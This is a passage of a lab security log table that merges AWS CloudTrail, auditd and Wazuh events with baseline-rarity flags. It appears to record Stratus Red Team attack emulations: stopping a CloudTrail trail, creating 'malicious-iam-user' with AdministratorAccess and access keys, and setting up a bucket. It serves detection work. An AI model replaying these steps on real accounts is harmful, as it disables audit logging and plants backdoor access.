| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeVpcAttribute ×2 | ec2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeRule | name=lab-guardduty-findings | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | events | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:ListTargetsByRule | events | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeLogGroups | logs | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | logs | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeResourcePolicies | logs | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-wazuh | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=lab-nightly-stop | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-server | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:ListRolePolicies ×2 | roleName=lab-server | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetDetector | detectorId=b25fab7bd22d45afa5dc17f4977b708b | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups ×2 | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSubnets ×2 | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables ×2 | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSubnets | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeVpcAttribute | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeNetworkAcls | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeInternetGateways | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups ×3 | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeNetworkInterfaces | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSubnets | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups | ec2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetRolePolicy ×2 | roleName=lab-nightly-stop | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies ×2 | roleName=lab-server | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetInstanceProfile | iam | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-nightly-stop | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:GetInstanceProfile | iam | never seen in baseline |
| 02:55:53 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies ×3 | roleName=lab-wazuh | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeVpcEndpoints | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×5 | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketPublicAccessBlock | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSubnets | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×3 | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×3 | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketOwnershipControls | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribePrefixLists | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeTrails | cloudtrail | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetTrailStatus | name=arn:aws:cloudtrail:us-west-2:123456789012:trail/lab-trail | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:ListTags | cloudtrail | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroupRules ×2 | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:54 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-wazuh | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 02:55:55 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeVpcs ×2 | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeVolumes | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceTypes | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeTags | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeVolumes ×2 | ec2 | never seen in baseline |
| 02:55:56 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×5 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:57 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 02:55:57 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:57 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 02:55:57 | aws | cloudtrail | sso:alice | aws:DescribeInstanceAttribute ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:55:57 | aws | cloudtrail | sso:alice | aws:DescribeInstanceCreditSpecifications | ec2 | never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupEgress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:55:59 | aws | cloudtrail | sso:alice | aws:AuthorizeSecurityGroupIngress | ec2 | rare alert 80202 level 3; never seen in baseline |
| 02:56:03 | aws | cloudtrail | sso:alice | aws:StartInstances ×2 | ec2 | rare alert 80202 level 3 |
| 02:56:04 | aws | cloudtrail | sso:alice | aws:DescribeInstanceStatus (Client.InvalidParameterValue) | ec2 | never seen in baseline |
| 02:56:15 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:16 | lab-data | postgres |  | db:connection_received | connection received: host=[local] | never seen in baseline |
| 02:56:16 | lab-data | postgres | lab-data/db:postgres | db:connection_authenticated | connection authenticated: identity="postgres" method=peer (/etc/postgresql/16/main/pg_hba.conf:118) | never seen in baseline |
| 02:56:16 | lab-data | postgres | lab-data/db:postgres | db:connection_authorized | connection authorized: user=postgres database=template1 application_name=psql | never seen in baseline |
| 02:56:16 | lab-data | postgres | lab-data/db:postgres | db:statement |  | never seen in baseline |
| 02:56:16 | lab-data | postgres | lab-data/db:postgres | db:disconnection | disconnection: session time: 0:00:00.002 user=postgres database=template1 host=[local] | never seen in baseline |
| 02:56:16 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:16 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:16 | lab-data | auditd |  | exec:psql | /usr/lib/postgresql/16/bin/psql -h /var/run/postgresql --port 5432 -w -Xc | never seen in baseline |
| 02:56:16 | lab-data | auditd | lab-data/root | exec:true | /bin/true | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:systemctl | systemctl show --property=Id,ActiveState,UnitFileState,Type,Names,NeedDaemonReload snap.amazon-ssm-agent.amazon-ssm-agen | seen 9x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:findmnt | findmnt | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:date | date | seen 3x in 4h of baseline |
| 02:56:17 | lab-data | auditd |  | exec:findmnt | findmnt --kernel /var/tmp | never seen in baseline |
| 02:56:17 | lab-data | auditd |  | exec:date | date +%Y%m%d%H%M%S | seen 3x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:agetty | /sbin/agetty -o --keep-baud 115200,57600,38400,9600 - vt220 | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:basename | basename /usr/bin/savelog | seen 2x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:agetty | /sbin/agetty -o --noclear - linux | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:dirname | dirname -- /var/log/dmesg | seen 2x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:basename | basename -- /var/log/dmesg | seen 2x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:rm | rm -f -- /var/log//dmesg.4 /var/log//dmesg.4.gz | seen 11x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:gzip | gzip -f -9 /var/log//dmesg.0 | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:mv | mv -f -- /var/log//dmesg.0.gz /var/log//dmesg.1.gz | seen 1x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chmod | chmod -- 640 /var/log//dmesg.1.gz | seen 8x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:touch | touch -- /var/log/dmesg.new | seen 3x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chown | chown --reference=/var/log/dmesg -- /var/log/dmesg.new | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chmod | chmod --reference=/var/log/dmesg -- /var/log/dmesg.new | seen 8x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:ln | ln -f -- /var/log/dmesg /var/log//dmesg.0 | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:mv | mv -f -- /var/log/dmesg.new /var/log/dmesg | seen 1x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chmod | chmod -- 640 /var/log//dmesg.0 | seen 8x in 4h of baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:journalctl | /bin/journalctl --boot 0 --dmesg --output short-monotonic --quiet --no-pager | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chgrp | /bin/chgrp adm /var/log/dmesg | never seen in baseline |
| 02:56:17 | lab-data | auditd | lab-data/root | exec:chmod | /bin/chmod 0640 /var/log/dmesg | seen 8x in 4h of baseline |
| 02:56:18 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:19 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:19 | lab-data | auditd | lab-data/root | exec:systemd-update-utmp | /usr/lib/systemd/systemd-update-utmp runlevel | never seen in baseline |
| 02:56:19 | lab-data | auditd |  | audit_system_runlevel:systemd-update-utmp" | "systemd-update-utmp" | never seen in baseline |
| 02:56:20 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:agetty ×2 | /sbin/agetty -o --noclear - linux | never seen in baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:mv ×2 | mv -f -- /var/log//dmesg.1.gz /var/log//dmesg.2.gz | seen 3x in 4h of baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:chown | chown --reference=/var/log/dmesg -- /var/log/dmesg.new | never seen in baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:ln | ln -f -- /var/log/dmesg /var/log//dmesg.0 | never seen in baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:mv | mv -f -- /var/log/dmesg.new /var/log/dmesg | seen 3x in 4h of baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:journalctl | /bin/journalctl --boot 0 --dmesg --output short-monotonic --quiet --no-pager | seen 17x in 4h of baseline |
| 02:56:20 | lab-app | auditd | lab-app/root | exec:chgrp | /bin/chgrp adm /var/log/dmesg | never seen in baseline |
| 02:56:21 | lab-data | auditd | lab-data/root | exec:systemd-detect-virt | systemd-detect-virt --quiet --container | seen 1x in 4h of baseline |
| 02:56:21 | lab-data | auditd | lab-data/root | exec:uname | uname -p | seen 6x in 4h of baseline |
| 02:56:21 | lab-data | auditd | lab-data/root | exec:tee | tee -a /var/log/cloud-init-output.log | never seen in baseline |
| 02:56:22 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation ×2 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:23 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation ×3 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:26 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:26 | lab-app | auditd | lab-app/root | exec:systemd-update-utmp | /usr/lib/systemd/systemd-update-utmp runlevel | never seen in baseline |
| 02:56:26 | lab-app | auditd |  | audit_system_runlevel:systemd-update-utmp" | "systemd-update-utmp" | never seen in baseline |
| 02:56:31 | lab-data | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:33 | lab-app | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:35 | aws | cloudtrail | sso:alice | aws:DescribeInstanceInformation | ssm | never seen in baseline |
| 02:56:38 | lab-nat | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:39 | lab-app | other |  | ossec | ossec: Agent started: 'lab-app->any'. | rare alert 503 level 3 |
| 02:56:45 | lab-data | other |  | ossec | ossec: Agent started: 'lab-data->any'. | rare alert 503 level 3 |
| 02:56:48 | lab-app | auditd |  | audit_bpf:? ×3 |  | seen 8x in 4h of baseline |
| 02:56:49 | lab-wazuh | other |  | ossec | ossec: Manager started. | rare alert 502 level 3 |
| 02:56:50 | lab-app | auditd | lab-app/root | exec:ss | ss | seen 12x in 4h of baseline |
| 02:56:52 | lab-app | auditd |  | audit_bpf:? ×3 |  | seen 8x in 4h of baseline |
| 02:56:53 | lab-data | auditd | lab-data/root | exec:gawk | awk | seen 3x in 4h of baseline |
| 02:56:54 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 02:56:55 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:56:57 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 02:56:58 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 02:56:58 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 02:56:58 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 02:57:01 | lab-data | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:57:03 | lab-app | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:57:08 | lab-nat | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:57:11 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 02:57:27 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 02:57:30 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:30 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:30 | aws | cloudtrail | sso:alice | aws:GetBucketTagging (NoSuchTagSet) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:30 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:30 | aws | cloudtrail | sso:alice | aws:CreateBucket | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:PutBucketPolicy | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:PutBucketPolicy | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | rare alert 80202 level 3; never seen in baseline |
| 02:57:31 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle (NoSuchLifecycleConfiguration) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:GetBucketTagging | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:CreateTrail | name=stratus-red-team-ct-stop-b5083aa6-trail | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:StartLogging | name=stratus-red-team-ct-stop-b5083aa6-trail | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:DescribeTrails | cloudtrail | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:GetTrailStatus | name=stratus-red-team-ct-stop-b5083aa6-trail | never seen in baseline |
| 02:57:32 | aws | cloudtrail | sso:alice | aws:GetEventSelectors | trailName=stratus-red-team-ct-stop-b5083aa6-trail | never seen in baseline |
| 02:57:33 | aws | cloudtrail | sso:alice | aws:ListTags | cloudtrail | never seen in baseline |
| 02:57:34 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 02:57:35 | aws | cloudtrail | sso:alice | aws:StopLogging ×2 | name=stratus-red-team-ct-stop-b5083aa6-trail | rare alert 80202 level 3; never seen in baseline |
| 02:57:39 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:58:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 02:59:06 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes ×2 | ec2 | never seen in baseline |
| 02:59:08 | aws | cloudtrail | sso:alice | aws:CreateUser ×2 | userName=malicious-iam-user | rare alert 80202 level 3; never seen in baseline |
| 02:59:08 | aws | cloudtrail | sso:alice | aws:AttachUserPolicy ×2 | userName=malicious-iam-user policyArn=arn:aws:iam::aws:policy/AdministratorAccess | rare alert 80202 level 3; never seen in baseline |
| 02:59:09 | aws | cloudtrail | sso:alice | aws:CreateAccessKey ×2 | userName=malicious-iam-user | rare alert 80202 level 3; never seen in baseline |
| 03:00:02 | lab-app | auditd | lab-app/root | exec:ls ×2 | ls | seen 13x in 4h of baseline |
| 03:00:02 | lab-app | auditd |  | exec:/opt/zeek/bin/zeek | /opt/zeek/bin/zeek -N | never seen in baseline |
| 03:00:04 | lab-app | auditd | lab-app/root | audit_anom_promiscuous:? |  | alert 80710 level 10; never seen in baseline |
| 03:00:11 | lab-app | auditd | lab-app/root | exec:sendmail | /usr/sbin/sendmail -FCronDaemon -i -B8BITMIME -oem root | seen 4x in 4h of baseline |
| 03:00:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:00:40 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 03:00:43 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 03:00:46 | aws | cloudtrail | sso:alice | aws:CreateBucket ×2 | bucketName=stratus-red-team-bdbp-559b7eb4 | rare alert 80202 level 3; never seen in baseline |
| 03:00:46 | aws | cloudtrail | sso:alice | aws:GetBucketTagging (NoSuchTagSet) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
